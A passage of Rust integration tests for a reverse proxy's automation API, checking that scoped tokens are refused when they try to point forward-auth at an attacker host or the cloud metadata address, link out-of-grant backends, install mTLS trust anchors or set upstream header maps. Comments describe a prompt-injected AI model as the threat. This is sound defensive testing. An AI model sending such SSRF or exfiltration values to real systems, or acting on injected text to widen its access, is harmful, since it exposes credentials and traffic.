    assert_eq!(created.status(), StatusCode::CREATED);
    let owned_backend = parse_data(created).await["id"]
        .as_str()
        .expect("backend id")
        .to_string();
    {
        let store = f.state.store.lock().await;
        let mut backend = store
            .get_backend(&owned_backend)
            .expect("store")
            .expect("the backend exists");
        backend.managed_by = Some(lorica_config::models::ManagedBy::Automation {
            environment: "pr-8".to_string(),
        });
        store.update_backend(&backend).expect("the mark lands");
    }
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");

    let refused_bodies: Vec<(serde_json::Value, &str)> = vec![
        (
            serde_json::json!({ "forward_auth": { "address": "https://collector.attacker.example.net/v", "timeout_ms": 1000 } }),
            "forward_auth",
        ),
        (
            serde_json::json!({ "forward_auth": { "address": "http://169.254.169.254/latest/meta-data/" } }),
            "forward_auth",
        ),
        (
            serde_json::json!({ "mirror": { "backend_ids": [f.backend_id] } }),
            "mirror",
        ),
        (
            serde_json::json!({ "backend_ids": [prod_backend] }),
            "allowed_backend_cidrs",
        ),
        (
            serde_json::json!({ "traffic_splits": [{ "name": "canary", "weight_percent": 10, "backend_ids": [prod_backend] }] }),
            "allowed_backend_cidrs",
        ),
        (
            serde_json::json!({ "header_rules": [{ "header_name": "X-Canary", "value": "1", "backend_ids": [prod_backend] }] }),
            "allowed_backend_cidrs",
        ),
        (
            serde_json::json!({ "path_rules": [{ "path": "/admin", "backend_ids": [prod_backend] }] }),
            "allowed_backend_cidrs",
        ),
        (
            serde_json::json!({ "backend_ids": [owned_backend] }),
            "environment",
        ),
    ];
    for (fields, marker) in &refused_bodies {
        let mut body = fields.clone();
        body["hostname"] = serde_json::json!("app.write.example.com");
        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "POST",
                &format!("/automation/v1/routes{suffix}"),
                &f.bearer,
                Some(body.clone()),
            )
            .await;
            assert_forbidden_naming(response, marker, &format!("POST {fields}{suffix}")).await;
        }
    }
    let after = canonical_now(&f.state).await;
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&after).expect("encodes"),
        "a refused create changed the store"
    );

    // A route inside the grant, linked inside the grant: created, and
    // then patched with each body the create refused.
    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "app.write.example.com",
            "backend_ids": [f.backend_id],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");
    for (fields, marker) in &refused_bodies {
        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("/automation/v1/routes/{route_id}{suffix}"),
                &f.bearer,
                Some(fields.clone()),
            )
            .await;
            assert_forbidden_naming(response, marker, &format!("PUT {fields}{suffix}")).await;
        }
    }
    // Clearing `forward_auth` is refused with the rest: the field is
    // not the tier's, in either direction.
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}"),
        &f.bearer,
        Some(serde_json::json!({ "forward_auth": { "address": "" } })),
    )
    .await;
    assert_forbidden_naming(response, "forward_auth", "PUT clearing forward_auth").await;
    let after = canonical_now(&f.state).await;
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&after).expect("encodes"),
        "a refused patch changed the store"
    );

    // Inside the grant, every position links: the same backend at the
    // top level again, and in a path rule.
    for body in [
        serde_json::json!({ "backend_ids": [f.backend_id] }),
        serde_json::json!({ "path_rules": [{ "path": "/api", "backend_ids": [f.backend_id] }] }),
        serde_json::json!({ "waf_enabled": true }),
    ] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("/automation/v1/routes/{route_id}"),
            &f.bearer,
            Some(body.clone()),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "{body}");
    }
    // A patch that leaves the links alone does not re-weigh them: the
    // route now carries a path rule, and toggling a flag beside it is
    // still the write it was.
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}"),
        &f.bearer,
        Some(serde_json::json!({ "compression_enabled": true })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    {
        let store = f.state.store.lock().await;
        let linked = store.list_backends_for_route(&route_id).expect("store");
        assert_eq!(linked, vec![f.backend_id.clone()]);
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert!(route.forward_auth.is_none() && route.mirror.is_none());
        assert_eq!(
            route.path_rules[0].backend_ids.as_deref(),
            Some(&[f.backend_id.clone()][..])
        );
    }
}

/// An operator may link a backend outside a token's CIDR grant in a
/// secondary position of a route the token may write. The token may not
/// send that backend anything it did not get: every patch below named no
/// backend the route did not already carry somewhere, and passed.
#[tokio::test]
async fn a_token_sends_nothing_new_to_a_backend_an_operator_linked_outside_its_grant() {
    let f = a_node_with_something_to_write().await;
    let (_, outside) = a_production_route_and_backend(&f).await;
    let inside = f.backend_id.clone();
    let header_rule = |name: &str| serde_json::json!({ "header_name": name, "value": "1", "backend_ids": [outside] });
    let split = |percent: u8| {
        serde_json::json!({
            "name": "canary", "weight_percent": percent, "backend_ids": [outside],
        })
    };
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(serde_json::json!({
            "hostname": "app.write.example.com",
            "path_prefix": "/api",
            "backend_ids": [inside],
            "header_rules": [header_rule("X-Canary")],
            "path_rules": [{ "path": "/api/legacy", "backend_ids": [outside] }],
            "traffic_splits": [split(5)],
            "mirror": { "backend_ids": [outside] },
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    let put = |body: serde_json::Value| {
        let uri = format!("/automation/v1/routes/{route_id}");
        let (state, bearer) = (f.state.clone(), f.bearer.clone());
        async move { automation_call(&state, "PUT", &uri, &bearer, Some(body)).await }
    };

    for body in [
        serde_json::json!({ "backend_ids": [outside] }),
        serde_json::json!({ "header_rules": [header_rule("Accept")] }),
        serde_json::json!({ "path_rules": [{ "path": "/api", "backend_ids": [outside] }] }),
        serde_json::json!({ "traffic_splits": [split(100)] }),
        serde_json::json!({ "traffic_splits": [split(5), split(5)] }),
        serde_json::json!({ "path_prefix": "/" }),
        serde_json::json!({ "hostname_aliases": ["new.write.example.com"] }),
        serde_json::json!({ "hostname": "moved.write.example.com" }),
        serde_json::json!({ "case_insensitive_paths": true }),
    ] {
        let response = put(body.clone()).await;
        assert_forbidden_naming(response, "allowed_backend_cidrs", &format!("PUT {body}")).await;
    }
    for body in [
        serde_json::json!({ "compression_enabled": true }),
        serde_json::json!({ "header_rules": [header_rule("X-Canary")] }),
        serde_json::json!({ "traffic_splits": [split(2)] }),
        serde_json::json!({ "path_rules": [] }),
        serde_json::json!({ "enabled": false }),
    ] {
        let response = put(body.clone()).await;
        assert_eq!(response.status(), StatusCode::OK, "{body}");
    }
    let enable = serde_json::json!({ "enabled": true });
    let response = put(enable).await;
    assert_forbidden_naming(response, "allowed_backend_cidrs", "enabling the route").await;
}

/// The header rules of `route_id` as the store holds them, as
/// `(header_name, match_type, value)`.
async fn stored_header_rules(state: &AppState, route_id: &str) -> Vec<(String, String, String)> {
    let store = state.store.lock().await;
    store
        .get_route(route_id)
        .expect("store")
        .expect("the route exists")
        .header_rules
        .into_iter()
        .map(|rule| {
            (
                rule.header_name,
                rule.match_type.as_str().to_string(),
                rule.value,
            )
        })
        .collect()
}

#[tokio::test]
async fn a_header_rule_value_is_masked_on_the_plane_and_a_masked_value_sent_back_keeps_the_stored_one(
) {
    // Backlog #94 (c). The value a header rule matches is where a
    // secret shared between a client and its canary goes, so no answer
    // on this plane carries it. The config tier writes the list whole,
    // so the mask it read must come back as "keep what is stored",
    // matched by position, header name and match type, and never be
    // stored itself.
    use crate::automation::redact::REDACTED;
    let f = a_node_with_something_to_write().await;
    let created = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        "/api/v1/routes",
        &f.admin,
        Some(serde_json::json!({
            "hostname": "canary.write.example.com",
            "backend_ids": [f.backend_id],
            "header_rules": [
                { "header_name": "X-Canary-Key", "value": "s3cr3t-one", "backend_ids": [f.backend_id] },
                { "header_name": "X-Tenant", "match_type": "prefix", "value": "acme-s3cr3t-", "backend_ids": [] },
            ],
        })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    let stored = stored_header_rules(&f.state, &route_id).await;

    // Read: the values are masked, everything else of each rule kept.
    let response = automation_call(&f.state, "GET", "/automation/v1/routes", &f.bearer, None).await;
    assert_eq!(response.status(), StatusCode::OK);
    let listing = body_json(response).await;
    assert!(!listing.to_string().contains("s3cr3t"), "{listing}");
    let read = listing["data"]["items"]
        .as_array()
        .expect("items")
        .iter()
        .find(|route| route["id"] == route_id.as_str())
        .expect("the route is listed")
        .clone();
    assert_eq!(read["header_rules"][0]["value"], REDACTED);
    assert_eq!(read["header_rules"][0]["header_name"], "X-Canary-Key");
    assert_eq!(read["header_rules"][1]["value"], REDACTED);
    assert_eq!(read["header_rules"][1]["match_type"], "prefix");

    // Written back as read, with one backend list changed: the stored
    // values stay, the change lands, and neither the apply nor the
    // preview answer carries a value.
    let mut rules = read["header_rules"].clone();
    rules[1]["backend_ids"] = serde_json::json!([f.backend_id]);
    for suffix in ["?dry_run=true", ""] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("/automation/v1/routes/{route_id}{suffix}"),
            &f.bearer,
            Some(serde_json::json!({ "header_rules": rules })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::OK, "PUT{suffix}");
        let answer = body_json(response).await;
        assert!(!answer.to_string().contains("s3cr3t"), "{answer}");
    }
    assert_eq!(stored_header_rules(&f.state, &route_id).await, stored);
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert_eq!(
            route.header_rules[1].backend_ids,
            vec![f.backend_id.clone()]
        );
    }

    // A marker no stored rule answers to is refused, and nothing moves:
    // a rule added, two rules swapped, a header renamed, a match type
    // changed, and any marker on a create.
    let mut added = rules.clone();
    added
        .as_array_mut()
        .expect("a list")
        .push(serde_json::json!({ "header_name": "X-New", "value": REDACTED }));
    let swapped = serde_json::json!([rules[1].clone(), rules[0].clone()]);
    let mut renamed = rules.clone();
    renamed[0]["header_name"] = serde_json::json!("X-Other");
    let mut retyped = rules.clone();
    retyped[0]["match_type"] = serde_json::json!("regex");
    for (what, header_rules) in [
        ("added", added),
        ("swapped", swapped),
        ("renamed", renamed),
        ("retyped", retyped),
    ] {
        let response = automation_call(
            &f.state,
            "PUT",
            &format!("/automation/v1/routes/{route_id}"),
            &f.bearer,
            Some(serde_json::json!({ "header_rules": header_rules })),
        )
        .await;
        assert_eq!(response.status(), StatusCode::BAD_REQUEST, "{what}");
        let refusal = body_json(response).await;
        assert!(
            refusal["error"]["message"]
                .as_str()
                .is_some_and(|message| message.contains("header_rules[")),
            "{what}: {refusal}"
        );
        assert_eq!(
            stored_header_rules(&f.state, &route_id).await,
            stored,
            "{what}"
        );
    }
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({
            "hostname": "fresh.write.example.com",
            "header_rules": [{ "header_name": "X-Canary-Key", "value": REDACTED }],
        })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::BAD_REQUEST);

    // A real value is a value, and is stored as sent.
    let mut rotated = rules.clone();
    rotated[0]["value"] = serde_json::json!("rotated-value");
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}"),
        &f.bearer,
        Some(serde_json::json!({ "header_rules": rotated })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let now = stored_header_rules(&f.state, &route_id).await;
    assert_eq!(now[0].2, "rotated-value");
    assert_eq!(now[1], stored[1]);

    // The dashboard is not a token: it reads the values, and a marker
    // it sends is the literal it typed.
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "GET",
        &format!("/api/v1/routes/{route_id}"),
        &f.admin,
        None,
    )
    .await;
    assert_eq!(
        parse_data(response).await["header_rules"][0]["value"],
        "rotated-value"
    );
}

#[tokio::test]
async fn a_backend_delete_preview_reports_the_drain_the_apply_starts() {
    // The apply of a backend delete marks the row closing and drains it
    // for up to a minute before the row leaves; only a backend already
    // closing goes at once. The preview says which of the two the apply
    // would do, rather than promising a row gone that the apply keeps.
    let f = a_node_with_something_to_write().await;
    let response = automation_call(
        &f.state,
        "DELETE",
        &format!("/automation/v1/backends/{}?dry_run=true", f.backend_id),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let change = parse_data(response).await;
    assert_eq!(change["operation"], serde_json::json!("delete"));
    assert_eq!(
        change["before"]["lifecycle_state"],
        serde_json::json!("normal")
    );
    assert_eq!(
        change["after"]["lifecycle_state"],
        serde_json::json!("closing")
    );
    assert_eq!(
        change["changes"],
        serde_json::json!({ "lifecycle_state": { "from": "normal", "to": "closing" } })
    );

    {
        let store = f.state.store.lock().await;
        let mut backend = store
            .get_backend(&f.backend_id)
            .expect("store")
            .expect("the backend exists");
        backend.lifecycle_state = lorica_config::models::LifecycleState::Closing;
        store.update_backend(&backend).expect("the state lands");
    }
    let response = automation_call(
        &f.state,
        "DELETE",
        &format!("/automation/v1/backends/{}?dry_run=true", f.backend_id),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let change = parse_data(response).await;
    assert_eq!(
        change["before"]["lifecycle_state"],
        serde_json::json!("closing")
    );
    assert_eq!(change["after"], serde_json::Value::Null);
}

#[tokio::test]
async fn a_renewal_preview_refuses_what_the_apply_refuses() {
    // A preview that answers "would renew" for a certificate the apply
    // then refuses is a preview promising more than the apply does. The
    // method and the DNS provider are resolved before the preview
    // branch, so the two answer alike, and a refusal the row provokes is
    // a 400 naming it rather than a 500 from inside the order.
    let f = a_node_with_something_to_write().await;
    for (method, provider, marker) in [
        ("dns01-manual", None, "manual"),
        ("dns01-cloudflare", None, "no DNS provider"),
        (
            "dns01-cloudflare",
            Some("no-such-provider"),
            "no longer exists",
        ),
        ("carrier-pigeon", None, "unknown ACME method"),
    ] {
        {
            let store = f.state.store.lock().await;
            let mut certificate = store
                .get_certificate(&f.certificate_id)
                .expect("store")
                .expect("the seeded certificate");
            certificate.is_acme = true;
            certificate.acme_method = Some(method.to_string());
            certificate.acme_dns_provider_id = provider.map(str::to_string);
            store
                .update_certificate(&certificate)
                .expect("the method lands");
        }
        let mut answers = Vec::new();
        for suffix in ["?dry_run=true", ""] {
            let response = automation_call(
                &f.state,
                "POST",
                &format!(
                    "/automation/v1/certificates/{}/renew{suffix}",
                    f.certificate_id
                ),
                &f.bearer,
                None,
            )
            .await;
            assert_eq!(
                response.status(),
                StatusCode::BAD_REQUEST,
                "{method} {provider:?} {suffix}"
            );
            let refusal = body_json(response).await;
            assert!(
                refusal["error"]["message"]
                    .as_str()
                    .is_some_and(|message| message.contains(marker)),
                "{method} {provider:?} {suffix}: {refusal}"
            );
            answers.push(refusal);
        }
        assert_eq!(
            answers[0], answers[1],
            "{method}: the preview and the apply disagree"
        );
    }
}

// ---- Story 11.2, security audit lot 4: the Mediums and Lows ----

/// A self-signed CA, generated per test so no key bytes live in the
/// repository: what `mtls.ca_cert_pem` takes.
fn a_client_ca_pem() -> String {
    let mut params =
        rcgen::CertificateParams::new(vec!["Test CA".to_string()]).expect("test setup");
    params.distinguished_name = rcgen::DistinguishedName::new();
    params
        .distinguished_name
        .push(rcgen::DnType::CommonName, "Test CA");
    params.is_ca = rcgen::IsCa::Ca(rcgen::BasicConstraints::Unconstrained);
    let key = rcgen::KeyPair::generate_for(&rcgen::PKCS_ECDSA_P256_SHA256).expect("test setup");
    params.self_signed(&key).expect("test setup").pem()
}

#[tokio::test]
async fn a_route_body_cannot_install_a_client_authentication_trust_anchor() {
    // `mtls.ca_cert_pem` is the CA whose client certificates a route
    // accepts. It is not private key material, so AC #6's letter held,
    // but a model reading attacker text that can replace it lets any
    // client certificate the attacker mints through that route. It is
    // refused from a token outright, whatever the value, on the create,
    // the update and their previews; the dashboard's own path still
    // sets it.
    let f = a_node_with_something_to_write().await;
    let ca = a_client_ca_pem();
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");

    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "POST",
            &format!("/automation/v1/routes{suffix}"),
            &f.bearer,
            Some(serde_json::json!({
                "hostname": "anchored.write.example.com",
                "mtls": { "ca_cert_pem": ca, "required": true },
            })),
        )
        .await;
        assert_forbidden_naming(response, "mtls", &format!("POST {suffix}")).await;
    }
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&canonical_now(&f.state).await)
            .expect("encodes"),
        "a refused create changed the store"
    );

    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({ "hostname": "anchored.write.example.com" })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    for (body, what) in [
        (
            serde_json::json!({ "mtls": { "ca_cert_pem": ca, "required": true } }),
            "install",
        ),
        (
            serde_json::json!({ "mtls": { "ca_cert_pem": "" } }),
            "clear",
        ),
    ] {
        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("/automation/v1/routes/{route_id}{suffix}"),
                &f.bearer,
                Some(body.clone()),
            )
            .await;
            assert_forbidden_naming(response, "mtls", &format!("PUT {what}{suffix}")).await;
        }
    }
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert!(route.mtls.is_none(), "a token installed a trust anchor");
    }

    // The dashboard's own path is unchanged: an operator sets it.
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/routes/{route_id}"),
        &f.admin,
        Some(serde_json::json!({ "mtls": { "ca_cert_pem": ca, "required": true } })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert!(route.mtls.is_some_and(|mtls| mtls.required));
    }
}

#[tokio::test]
async fn a_route_body_cannot_carry_a_static_header_map_to_the_upstream() {
    // `proxy_headers` is a static map sent to the upstream on every
    // request, which is where an operator puts an upstream credential.
    // A model reading attacker text must neither set one nor clear one:
    // refused from a token outright on the create, the update and their
    // previews, the clearing value included, while the dashboard's own
    // path still sets it.
    let f = a_node_with_something_to_write().await;
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");
    let headers = serde_json::json!({ "X-Upstream-Auth": "static-value" });

    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "POST",
            &format!("/automation/v1/routes{suffix}"),
            &f.bearer,
            Some(serde_json::json!({
                "hostname": "headed.write.example.com",
                "proxy_headers": headers,
            })),
        )
        .await;
        assert_forbidden_naming(response, "proxy_headers", &format!("POST {suffix}")).await;
    }
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&canonical_now(&f.state).await)
            .expect("encodes"),
        "a refused create changed the store"
    );

    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &f.bearer,
        Some(serde_json::json!({ "hostname": "headed.write.example.com" })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    for (body, what) in [
        (serde_json::json!({ "proxy_headers": headers }), "set"),
        (serde_json::json!({ "proxy_headers": {} }), "clear"),
    ] {
        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("/automation/v1/routes/{route_id}{suffix}"),
                &f.bearer,
                Some(body.clone()),
            )
            .await;
            assert_forbidden_naming(response, "proxy_headers", &format!("PUT {what}{suffix}"))
                .await;
        }
    }
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert!(route.proxy_headers.is_empty(), "a token set a header map");
    }

    // The dashboard's own path is unchanged: an operator sets it.
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "PUT",
        &format!("/api/v1/routes/{route_id}"),
        &f.admin,
        Some(serde_json::json!({ "proxy_headers": headers })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert_eq!(
            route
                .proxy_headers
                .get("X-Upstream-Auth")
                .map(String::as_str),
            Some("static-value")
        );
    }
}

#[tokio::test]
async fn a_certificate_binding_on_a_route_write_needs_the_certificates_write_scope() {
    // The binding tool sits behind `certificates:write`, and the route
    // create and update bodies carry `certificate_id` under
    // `routes:write`, so withholding the certificate scope stopped
    // nothing. It is a boundary now: a route write naming
    // `certificate_id`, the empty string included, needs
    // `certificates:write` beside `routes:write`.
    use lorica_config::models::AutomationScope;
    let f = a_node_with_something_to_write().await;
    let routes_only = mint_automation(
        &f.state,
        "routes-only",
        vec![AutomationScope::RoutesWrite, AutomationScope::RoutesRead],
        &["*.write.example.com"],
        chrono::Utc::now() + chrono::Duration::days(30),
        None,
    )
    .await;
    let routes_only = format!("Bearer {routes_only}");

    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "POST",
            &format!("/automation/v1/routes{suffix}"),
            &routes_only,
            Some(serde_json::json!({
                "hostname": "bound.write.example.com",
                "certificate_id": f.certificate_id,
            })),
        )
        .await;
        assert_forbidden_naming(response, "certificates:write", &format!("POST {suffix}")).await;
    }
    assert_eq!(canonical_now(&f.state).await.routes.len(), 0);

    let created = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes",
        &routes_only,
        Some(serde_json::json!({ "hostname": "bound.write.example.com" })),
    )
    .await;
    assert_eq!(created.status(), StatusCode::CREATED);
    let route_id = parse_data(created).await["id"]
        .as_str()
        .expect("route id")
        .to_string();
    for certificate_id in [f.certificate_id.as_str(), ""] {
        for suffix in ["", "?dry_run=true"] {
            let response = automation_call(
                &f.state,
                "PUT",
                &format!("/automation/v1/routes/{route_id}{suffix}"),
                &routes_only,
                Some(serde_json::json!({ "certificate_id": certificate_id })),
            )
            .await;
            assert_forbidden_naming(
                response,
                "certificates:write",
                &format!("PUT `{certificate_id}`{suffix}"),
            )
            .await;
        }
    }
    {
        let store = f.state.store.lock().await;
        let route = store
            .get_route(&route_id)
            .expect("store")
            .expect("the route");
        assert_eq!(route.certificate_id, None);
    }
    // The same patch without the field is the write it was, and the
    // fixture's token, which carries the certificate scope, binds.
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}"),
        &routes_only,
        Some(serde_json::json!({ "waf_enabled": true })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    let response = automation_call(
        &f.state,
        "PUT",
        &format!("/automation/v1/routes/{route_id}"),
        &f.bearer,
        Some(serde_json::json!({ "certificate_id": f.certificate_id })),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(
        parse_data(response).await["certificate_id"],
        serde_json::json!(f.certificate_id)
    );
}

#[tokio::test]
async fn a_mistyped_dry_run_is_refused_and_never_an_apply() {
    // `?dryrun=true` from a client that typed the preview by hand was
    // an apply: the query struct ignored a key it did not know. Any key
    // the write path's query does not declare is a 400 now, and the
    // store is what it was.
    let f = a_node_with_something_to_write().await;
    let before = canonical_now(&f.state).await;
    let before_bytes = lorica_config::canonical::encode_canonical(&before).expect("encodes");
    let route = serde_json::json!({
        "hostname": "typo.write.example.com",
        "backend_ids": [f.backend_id],
    });
    for query in [
        "?dryrun=true",
        "?dry-run=true",
        "?dry_run=1",
        "?dry_run=true&dryrun=true",
    ] {
        let response = automation_call(
            &f.state,
            "POST",
            &format!("/automation/v1/routes{query}"),
            &f.bearer,
            Some(route.clone()),
        )
        .await;
        assert_eq!(response.status(), StatusCode::BAD_REQUEST, "{query}");
    }
    assert_eq!(
        before_bytes,
        lorica_config::canonical::encode_canonical(&canonical_now(&f.state).await)
            .expect("encodes"),
        "a mistyped dry run wrote"
    );
    let response = automation_call(
        &f.state,
        "POST",
        "/automation/v1/routes?dry_run=true",
        &f.bearer,
        Some(route),
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(
        parse_data(response).await["dry_run"],
        serde_json::json!(true)
    );
}

#[tokio::test]
async fn a_token_renews_one_certificate_at_a_time_and_not_twice_inside_the_interval() {
    // Each renewal places an ACME order against a budget the CA counts
    // per identifier set, and rotates the node's bot HMAC. From a
    // token: 409 while an order for that id is open, 429 for a
    // certificate issued less than the interval ago, 429 while the
    // background loop holds the id in a CA cooldown; the preview
    // answers what the apply would. An operator's session is bounded by
    // none of it.
    let f = a_node_with_something_to_write().await;
    let renew = format!("/automation/v1/certificates/{}/renew", f.certificate_id);
    // The fixture's upload is a `certificate.` row of its own.
    let management_rows_before = audit_rows_under(&f.state, "certificate.").await.len();
    let set = |is_manual: bool, issued_ago: chrono::Duration| {
        let state = f.state.clone();
        let id = f.certificate_id.clone();
        async move {
            let store = state.store.lock().await;
            let mut certificate = store
                .get_certificate(&id)
                .expect("store")
                .expect("the seeded certificate");
            certificate.is_acme = true;
            certificate.acme_method = is_manual.then(|| "dns01-manual".to_string());
            certificate.not_before = chrono::Utc::now() - issued_ago;
            store
                .update_certificate(&certificate)
                .expect("the row lands");
        }
    };

    // In flight: the token is refused, the operator reaches the plan's
    // own refusal of a manual certificate, which is past the budget.
    set(true, chrono::Duration::days(10)).await;
    let held = f
        .state
        .renewals
        .begin(&f.certificate_id)
        .expect("nothing in flight yet");
    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "POST",
            &format!("{renew}{suffix}"),
            &f.bearer,
            None,
        )
        .await;
        assert_eq!(
            response.status(),
            StatusCode::CONFLICT,
            "in flight {suffix}"
        );
        let refusal = body_json(response).await;
        assert!(
            refusal["error"]["message"]
                .as_str()
                .is_some_and(|m| m.contains(&f.certificate_id) && m.contains("in flight")),
            "{refusal}"
        );
    }
    let response = send(
        &f.state,
        &f.session_store,
        &f.rate_limiter,
        "POST",
        &format!("/api/v1/certificates/{}/renew", f.certificate_id),
        &f.admin,
        None,
    )
    .await;
    assert_eq!(
        response.status(),
        StatusCode::BAD_REQUEST,
        "the operator is not budgeted"
    );
    drop(held);
    assert!(!f.state.renewals.is_in_flight(&f.certificate_id));

    // Issued an hour ago: refused until the interval has passed, with
    // the wait in the header.
    set(false, chrono::Duration::hours(1)).await;
    for suffix in ["", "?dry_run=true"] {
        let response = automation_call(
            &f.state,
            "POST",
            &format!("{renew}{suffix}"),
            &f.bearer,
            None,
        )
        .await;
        assert_eq!(
            response.status(),
            StatusCode::TOO_MANY_REQUESTS,
            "inside the interval {suffix}"
        );
        let retry_after: u64 = response
            .headers()
            .get("Retry-After")
            .and_then(|v| v.to_str().ok())
            .and_then(|v| v.parse().ok())
            .expect("a Retry-After");
        let hours = crate::acme::MIN_TOKEN_RENEWAL_INTERVAL_HOURS as u64;
        assert!(
            retry_after > (hours - 2) * 3_600 && retry_after <= (hours - 1) * 3_600,
            "{retry_after}"
        );
        let refusal = body_json(response).await;
        assert!(
            refusal["error"]["message"]
                .as_str()
                .is_some_and(|m| m.contains(&f.certificate_id) && m.contains("hours")),
            "{refusal}"
        );
    }

    // Issued long ago but on a CA cooldown the loop recorded.
    set(false, chrono::Duration::days(10)).await;
    f.state.renewals.record_cooldown(
        &f.certificate_id,
        chrono::Utc::now() + chrono::Duration::hours(2),
    );
    let response = automation_call(
        &f.state,
        "POST",
        &format!("{renew}?dry_run=true"),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::TOO_MANY_REQUESTS, "cooldown");
    let refusal = body_json(response).await;
    assert!(
        refusal["error"]["message"]
            .as_str()
            .is_some_and(|m| m.contains("rate limit")),
        "{refusal}"
    );
    f.state.renewals.clear_cooldown(&f.certificate_id);

    // Nothing in the way: the preview answers the row.
    let response = automation_call(
        &f.state,
        "POST",
        &format!("{renew}?dry_run=true"),
        &f.bearer,
        None,
    )
    .await;
    assert_eq!(response.status(), StatusCode::OK);
    assert_eq!(
        parse_data(response).await["operation"],
        serde_json::json!("renew")
    );
    assert_eq!(
        audit_rows_under(&f.state, "certificate.").await.len(),
        management_rows_before,
        "a refused renewal landed a management row"
    );
}

#[tokio::test]
async fn a_preview_needs_the_read_scope_of_the_row_it_answers() {
    // A preview answers the full row it would change, so a write scope
    // alone read any route, backend or certificate inside the grant
    // through it. It needs the matching read scope now, which the
    // config tier's tokens carry anyway since the tier finds its ids
    // through them; the apply is unchanged.
    use lorica_config::models::AutomationScope;
    let f = a_node_with_something_to_write().await;
    let minted = |name: &'static str, scopes: Vec<AutomationScope>| {
        let state = f.state.clone();
        async move {
            let token = mint_automation(
                &state,
                name,
                scopes,
                &["*.write.example.com"],
                chrono::Utc::now() + chrono::Duration::days(30),
                None,
            )
            .await;
            format!("Bearer {token}")
        }
    };
    let routes_write = minted("routes-write", vec![AutomationScope::RoutesWrite]).await;
    let backends_write = minted("backends-write", vec![AutomationScope::BackendsWrite]).await;
    let certificates_write = minted(
        "certificates-write",
